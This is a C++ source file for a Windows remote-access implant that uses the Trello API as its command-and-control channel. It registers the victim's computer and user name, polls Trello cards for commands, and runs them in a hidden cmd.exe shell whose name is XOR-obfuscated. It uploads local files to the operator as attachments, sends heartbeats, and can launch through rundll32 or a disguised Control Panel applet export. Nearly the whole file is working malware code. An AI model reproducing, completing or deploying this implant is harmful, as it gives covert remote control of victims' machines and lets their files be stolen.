// target.cpp — implant: register, poll commands, heartbeat
// Compile: see build.txt

#include "config.h"
#include "http_utils.h"
#include "trello_api.h"

#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
#include <cstdint>
#include <windows.h>
#include <atomic>
#include <cpl.h>

#ifndef CPL_DEFICON
#define CPL_DEFICON 0
#define CPL_DEFNAME (-1)
#define CPL_DEFINFO (-2)
#endif

#ifndef CPL_STARTWPARMSA
#define CPL_STARTWPARMSA 9
#define CPL_STARTWPARMSW 10
#endif

std::atomic<int> g_commandPollIntervalSecs{10};

HANDLE g_hShellStdinWrite  = NULL;
HANDLE g_hShellStdoutRead  = NULL;
HANDLE g_hShellProcess     = NULL;
bool   g_sessionActive     = false;

const std::string END_MARKER = "___CMD_END___";

// Add this function before StartSession()
std::string GetShellCommandLine() {
    // XOR-encoded bytes for "cmd.exe /D /Q" with key 0x5A
    unsigned char encoded[] = {
        0x39, 0x37, 0x3E, 0x74, 0x3F, 0x22, 0x3F,
        0x7A, 0x75, 0x1E, 0x7A, 0x75, 0x0B
    };
    const unsigned char key = 0x5A;

    std::string cmd;
    cmd.reserve(sizeof(encoded));

    for (unsigned char c : encoded) {
        cmd.push_back(static_cast<char>(c ^ key));
    }

    return cmd;
}

// ------------------------------------------------------------
// Persistent cmd.exe session
// ------------------------------------------------------------
bool StartSession() {
    if (g_sessionActive) return true;

    HANDLE hChildStdinRead, hChildStdinWrite;
    HANDLE hChildStdoutRead, hChildStdoutWrite;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };

    if (!CreatePipe(&hChildStdoutRead, &hChildStdoutWrite, &sa, 0)) return false;
    if (!CreatePipe(&hChildStdinRead, &hChildStdinWrite, &sa, 0)) {
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    SetHandleInformation(hChildStdinWrite, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hChildStdoutRead, HANDLE_FLAG_INHERIT, 0);

    PROCESS_INFORMATION pi = {0};
    STARTUPINFO si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput  = hChildStdinRead;
    si.hStdOutput = hChildStdoutWrite;
    si.hStdError  = hChildStdoutWrite;

    std::string cmdLine = GetShellCommandLine();
    std::vector<char> cmdBuf(cmdLine.begin(), cmdLine.end());
    cmdBuf.push_back('\0');

    if (!CreateProcess(NULL, cmdBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(hChildStdinRead);
        CloseHandle(hChildStdinWrite);
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    CloseHandle(hChildStdinRead);
    CloseHandle(hChildStdoutWrite);

    g_hShellStdinWrite = hChildStdinWrite;
    g_hShellStdoutRead = hChildStdoutRead;
    g_hShellProcess    = pi.hProcess;
    CloseHandle(pi.hThread);
    g_sessionActive = true;
    return true;
}

void StopSession() {
    if (!g_sessionActive) return;

    std::string exitCmd = "exit\r\n";
    DWORD written;
    WriteFile(g_hShellStdinWrite, exitCmd.c_str(), (DWORD)exitCmd.size(), &written, NULL);

    WaitForSingleObject(g_hShellProcess, 2000);
    TerminateProcess(g_hShellProcess, 0);

    CloseHandle(g_hShellStdinWrite);
    CloseHandle(g_hShellStdoutRead);
    CloseHandle(g_hShellProcess);

    g_hShellStdinWrite = NULL;
    g_hShellStdoutRead = NULL;
    g_hShellProcess    = NULL;
    g_sessionActive    = false;
}

std::string FeedCommand(const std::string& cmd) {
    if (!g_sessionActive) return "No active session";

    std::string fullCmd = cmd + " & echo " + END_MARKER + "\r\n";
    std::cout << "[*] Sending command: " << fullCmd << std::endl;

    DWORD written;
    if (!WriteFile(g_hShellStdinWrite, fullCmd.c_str(), (DWORD)fullCmd.size(), &written, NULL)) {
        std::cerr << "[-] Error: Failed to write to shell stdin.\n";
        return "Write to shell failed";
    }

    std::string output;
    char buf[4096];
    DWORD read;
    DWORD bytesAvail = 0;

    while (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
        output.append(buf, read);
        std::cout << "[*] Read " << read << " bytes from shell stdout.\n";

        if (output.find(END_MARKER) != std::string::npos) {
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
            while (PeekNamedPipe(g_hShellStdoutRead, NULL, 0, NULL, &bytesAvail, NULL) && bytesAvail > 0) {
                if (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
                    output.append(buf, read);
                }
            }
            break;
        }
    }

    size_t markerPos = output.find(END_MARKER);
    if (markerPos != std::string::npos) {
        output.erase(markerPos);
        while (!output.empty() && (output.back() == '\n' || output.back() == '\r')) {
            output.pop_back();
        }
    }

    std::cout << "[*] Final output after cleanup:\n" << output << std::endl;
    return output;
}

// ------------------------------------------------------------
// Host identity + registration
// ------------------------------------------------------------
std::string GetSystemName() {
    char buf[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buf);
    GetComputerNameA(buf, &size);
    return std::string(buf);
}

std::string GetLocalUserName() {
    char buf[256];
    DWORD size = sizeof(buf);
    GetUserNameA(buf, &size);
    return std::string(buf);
}

std::string GetPID() {
    return std::to_string(GetCurrentProcessId());
}

std::string PostSystemConfig(const std::string& sysName,
                             const std::string& userName,
                             const std::string& pid) {
    std::string cardName = sysName + "|" + userName + "|" + pid;
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(cardName) +
        "\",\"desc\":\"\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    size_t pos = response.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = response.find("\"", pos);
        if (end != std::string::npos)
            return response.substr(pos, end - pos);
    }
    return "";
}

// ------------------------------------------------------------
// File download (!download command)
// ------------------------------------------------------------
static std::string TrimPath(const std::string& path) {
    size_t start = path.find_first_not_of(" \t");
    if (start == std::string::npos) return "";
    size_t end = path.find_last_not_of(" \t");
    std::string trimmed = path.substr(start, end - start + 1);
    if (trimmed.size() >= 2 && trimmed.front() == '"' && trimmed.back() == '"')
        return trimmed.substr(1, trimmed.size() - 2);
    return trimmed;
}

static std::string BaseName(const std::string& path) {
    size_t slash = path.find_last_of("\\/");
    return (slash != std::string::npos) ? path.substr(slash + 1) : path;
}

struct FileReadResult {
    bool ok = false;
    std::string error;
    std::vector<uint8_t> data;
    std::string fileName;
};

static FileReadResult ReadLocalFile(const std::string& path) {
    FileReadResult result;
    std::string filePath = TrimPath(path);
    if (filePath.empty()) {
        result.error = "Empty file path.";
        return result;
    }

    DWORD attrs = GetFileAttributesA(filePath.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES) {
        result.error = "File not found. Error: " + std::to_string(GetLastError());
        return result;
    }
    if (attrs & FILE_ATTRIBUTE_DIRECTORY) {
        result.error = "Path is a directory, not a file.";
        return result;
    }

    HANDLE hFile = CreateFileA(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        result.error = "Cannot open file. Error: " + std::to_string(GetLastError());
        return result;
    }

    LARGE_INTEGER fileSize{};
    if (!GetFileSizeEx(hFile, &fileSize) || fileSize.QuadPart <= 0) {
        CloseHandle(hFile);
        result.error = "File is empty or size query failed.";
        return result;
    }
    if ((uint64_t)fileSize.QuadPart > TRELLO_ATTACHMENT_MAX_BYTES) {
        CloseHandle(hFile);
        result.error = "File too large (max 10 MB for Trello attachments).";
        return result;
    }

    result.data.resize((size_t)fileSize.QuadPart);
    DWORD bytesRead = 0;
    if (!ReadFile(hFile, result.data.data(), (DWORD)result.data.size(), &bytesRead, NULL) ||
        bytesRead != result.data.size()) {
        CloseHandle(hFile);
        result.error = "Failed to read file. Error: " + std::to_string(GetLastError());
        result.data.clear();
        return result;
    }
    CloseHandle(hFile);

    result.fileName = BaseName(filePath);
    result.ok = true;
    return result;
}

static void HandleDownload(const std::string& filePath, const std::string& resListId) {
    std::string command = "!download " + filePath;
    FileReadResult file = ReadLocalFile(filePath);
    if (!file.ok) {
        PostResults(command, file.error, resListId);
        return;
    }

    std::string cardId = CreateTrelloCard(resListId, command.substr(0, 50));
    if (cardId.empty()) {
        PostResults(command, "Failed to create result card for download.", resListId);
        return;
    }

    std::string attachUrl;
    if (!UploadCardAttachment(cardId, file.fileName, file.data, attachUrl)) {
        PostResults(command, "Failed to upload attachment to Trello.", resListId);
        return;
    }
    std::cout << "Download attachment uploaded successfully." << std::endl;
}

static void HandleUpload(const std::string& filePath, const std::string& resListId) {
    std::string command = "upload " + filePath;
    std::string cardId = CreateTrelloCard(resListId, command.substr(0, 50));
    if (cardId.empty()) {
        PostResults(command, "Failed to create result card for upload.", resListId);
        return;
    }

    std::string attachUrl;
    std::string error;
    if (!UploadFileToTrello(filePath, cardId, attachUrl, error)) {
        PostResults(command, error, resListId);
        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cardId).c_str());
        return;
    }

    std::cout << "[+] Upload complete. Card ID: " << cardId
              << " First attachment: " << attachUrl << std::endl;
}

// ------------------------------------------------------------
// Worker threads
// ------------------------------------------------------------
void CommandPollingLoop(const std::string& cmdListId, const std::string& resListId) {
    std::cout << "[Thread] Command polling started.\n";
    while (true) {
        std::cout << "[*] Polling for commands on private list...\n";
        std::string listPath = "/1/lists/" + cmdListId + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());

        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            std::string cmdId   = cardIds[0];
            std::string command = cardNames[0];
            std::cout << "[*] Command ID: " << cmdId << ", Name: " << command << std::endl;

            if (command.rfind("!set_poll ", 0) == 0) {
                try {
                    int secs = std::stoi(command.substr(10));
                    if (secs < 1) secs = 1;
                    g_commandPollIntervalSecs = secs;
                    PostResults(command, "Command poll interval set to " + std::to_string(secs) + " seconds.", resListId);
                } catch (...) {
                    PostResults(command, "Invalid interval. Use: !set_poll <seconds>", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_start") {
                if (!g_sessionActive) {
                    if (StartSession())
                        PostResults("!session_start", "Session started.", resListId);
                    else
                        PostResults("!session_start", "Failed to start session.", resListId);
                } else {
                    PostResults("!session_start", "Session already active.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_stop") {
                if (g_sessionActive) {
                    StopSession();
                    PostResults("!session_stop", "Session stopped.", resListId);
                } else {
                    PostResults("!session_stop", "No active session.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("!download ", 0) == 0) {
                HandleDownload(command.substr(10), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("upload ", 0) == 0) {
                HandleUpload(command.substr(7), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (g_sessionActive) {
                std::string result = FeedCommand(command);
                DWORD exitCode;
                if (!GetExitCodeProcess(g_hShellProcess, &exitCode) || exitCode != STILL_ACTIVE) {
                    StopSession();
                    result += "\n[Shell terminated unexpectedly]";
                }
                PostResults(command, result, resListId);
                DeleteCommandCard(cmdId);
            }
        }

        std::this_thread::sleep_for(std::chrono::seconds(g_commandPollIntervalSecs.load()));
    }
}

void HeartbeatLoop(const std::string& statusCardId) {
    std::cout << "[Thread] Heartbeat started.\n";
    while (true) {
        std::string putPath = "/1/cards/" + statusCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());
        std::string putBody = "{\"desc\":\"" + std::to_string(std::time(nullptr)) + "\"}";
        HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[Heartbeat] Updated status card.\n";
        std::this_thread::sleep_for(std::chrono::seconds(30));
    }
}

static void RunImplant() {
    std::string sysName  = GetSystemName();
    std::string userName = GetLocalUserName();
    std::string pid      = GetPID();

    std::string myCardId = PostSystemConfig(sysName, userName, pid);
    if (myCardId.empty()) {
        Sleep(5000);
        return;
    }
    std::cout << "[+] Registration card posted: " << myCardId << std::endl;

    std::string cmdListId, resListId;
    bool gotLists = false;

    while (!gotLists) {
        std::string cardPath = "/1/cards/" + myCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wCardPath(cardPath.begin(), cardPath.end());
        std::string cardJson = HttpGet(L"api.trello.com", wCardPath.c_str());

        if (!cardJson.empty()) {
            std::string desc = JsonExtractString(cardJson, "desc");
            std::cout << "Description: " << desc << std::endl;
            size_t p1 = desc.find("\"cmdListId\":\"");
            size_t p2 = desc.find("\"resListId\":\"");
            if (p1 != std::string::npos && p2 != std::string::npos) {
                p1 += 13;
                size_t e1 = desc.find("\"", p1);
                cmdListId = desc.substr(p1, e1 - p1);

                p2 += 13;
                size_t e2 = desc.find("\"", p2);
                resListId = desc.substr(p2, e2 - p2);

                gotLists = true;
                std::cout << "[+] Received private lists: CMD=" << cmdListId
                          << " RES=" << resListId << std::endl;
            }
        }

        if (!gotLists) {
            std::cout << "[*] Waiting for attacker to provision lists...\n";
            Sleep(5000);
        }
    }

    std::string targetKey = sysName + "|" + userName + "|" + pid;

    std::string statusCardId;
    std::string resp = PostResults(targetKey, "Target has started polling on the Command list", STATUS_LIST_ID);
    if (resp.empty()) {
        std::cerr << "[-] Error: Failed to post status message.\n";
        return;
    }
    std::cout << "[+] Status message posted: " << resp << std::endl;

    size_t pos = resp.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = resp.find("\"", pos);
        if (end != std::string::npos) {
            statusCardId = resp.substr(pos, end - pos);
        }
    }

    std::thread cmdThread(CommandPollingLoop, cmdListId, resListId);
    std::thread heartbeatThread(HeartbeatLoop, statusCardId);
    cmdThread.detach();
    heartbeatThread.detach();

    std::cout << "[+] Both threads running. Main thread will now wait indefinitely...\n";
    while (true) {
        std::this_thread::sleep_for(std::chrono::hours(24));
    }
}

// rundll32-compatible export (signature must match what rundll32 passes)
extern "C" __declspec(dllexport) void CALLBACK Start(
    HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    (void)hwnd;
    (void)hinst;
    (void)lpszCmdLine;
    (void)nCmdShow;
    // Must block here — if Start returns, rundll32 exits and unloads this DLL,
    // which kills any detached worker threads before they finish.
    RunImplant();
}

static bool IsRundll32Invocation(UINT uMsg) {
    // Control Panel sends small CPL_* ids (1-10, 200); rundll32 passes HINSTANCE as arg 2.
    return uMsg >= 0x10000;
}

static void FillNewCplInfo(LPNEWCPLINFOW info) {
    if (!info) return;
    info->dwSize = sizeof(NEWCPLINFOW);
    info->dwFlags = 0;
    info->dwHelpContext = 0;
    info->lData = 0;
    info->hIcon = LoadIcon(nullptr, IDI_APPLICATION);
    wcscpy(info->szName, L"Target");
    wcscpy(info->szInfo, L"Target applet");
    info->szHelpFile[0] = L'\0';
}

extern "C" __declspec(dllexport) LRESULT CALLBACK CPlApplet(
    HWND hwndCPl, 
    UINT uMsg, 
    LPARAM lParam1, 
    LPARAM lParam2
) {
    if (IsRundll32Invocation(uMsg)) {
        (void)hwndCPl;
        (void)lParam1;
        (void)lParam2;
        RunImplant();
        return 0;
    }

    switch (uMsg) {
        case CPL_INIT:
            return TRUE; // Returns TRUE to signal successful initialization

        case CPL_GETCOUNT:
            return 1; // Number of applets supported by this DLL

        case CPL_INQUIRE: {
            LPCPLINFO lpCPlInfo = (LPCPLINFO)lParam2;
            lpCPlInfo->idIcon = CPL_DEFICON;
            lpCPlInfo->idName = CPL_DEFNAME;
            lpCPlInfo->idInfo = CPL_DEFINFO;
            lpCPlInfo->lData = 0;
            break;
        }

        case CPL_NEWINQUIRE: {
            FillNewCplInfo(reinterpret_cast<LPNEWCPLINFOW>(lParam2));
            break;
        }

        case CPL_DBLCLK:
        case CPL_STARTWPARMSA:
        case CPL_STARTWPARMSW: {
            RunImplant();
            break;
        }

        case CPL_STOP:
        case CPL_EXIT:
            break;
    }
    return 0;
}

// ------------------------------------------------------------
// Entry point
// ------------------------------------------------------------

// int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
//     std::string sysName  = GetSystemName();
//     std::string userName = GetLocalUserName();
//     std::string pid      = GetPID();

//     std::string myCardId = PostSystemConfig(sysName, userName, pid);
//     if (myCardId.empty()) {
//         Sleep(5000);
//         return 1;
//     }
//     std::cout << "[+] Registration card posted: " << myCardId << std::endl;

//     std::string cmdListId, resListId;
//     bool gotLists = false;

//     while (!gotLists) {
//         std::string cardPath = "/1/cards/" + myCardId + "?key=" + API_KEY + "&token=" + TOKEN;
//         std::wstring wCardPath(cardPath.begin(), cardPath.end());
//         std::string cardJson = HttpGet(L"api.trello.com", wCardPath.c_str());

//         if (!cardJson.empty()) {
//             std::string desc = JsonExtractString(cardJson, "desc");
//             std::cout << "Description: " << desc << std::endl;
//             size_t p1 = desc.find("\"cmdListId\":\"");
//             size_t p2 = desc.find("\"resListId\":\"");
//             if (p1 != std::string::npos && p2 != std::string::npos) {
//                 p1 += 13;
//                 size_t e1 = desc.find("\"", p1);
//                 cmdListId = desc.substr(p1, e1 - p1);

//                 p2 += 13;
//                 size_t e2 = desc.find("\"", p2);
//                 resListId = desc.substr(p2, e2 - p2);

//                 gotLists = true;
//                 std::cout << "[+] Received private lists: CMD=" << cmdListId
//                           << " RES=" << resListId << std::endl;
//             }
//         }

//         if (!gotLists) {
//             std::cout << "[*] Waiting for attacker to provision lists...\n";
//             Sleep(5000);
//         }
//     }

//     std::string targetKey = sysName + "|" + userName + "|" + pid;

//     std::string statusCardId;
//     std::string resp = PostResults(targetKey, "Target has started polling on the Command list", STATUS_LIST_ID);
//     if (resp.empty()) {
//         std::cerr << "[-] Error: Failed to post status message.\n";
//         return 1;
//     }
//     std::cout << "[+] Status message posted: " << resp << std::endl;

//     size_t pos = resp.find("\"id\":\"");
//     if (pos != std::string::npos) {
//         pos += 6;
//         size_t end = resp.find("\"", pos);
//         if (end != std::string::npos) {
//             statusCardId = resp.substr(pos, end - pos);
//         }
//     }

//     std::thread cmdThread(CommandPollingLoop, cmdListId, resListId);
//     std::thread heartbeatThread(HeartbeatLoop, statusCardId);
//     cmdThread.detach();
//     heartbeatThread.detach();

//     std::cout << "[+] Both threads running. Main thread will now wait indefinitely...\n";
//     while (true) {
//         std::this_thread::sleep_for(std::chrono::hours(24));
//     }
//     return 0;
// }
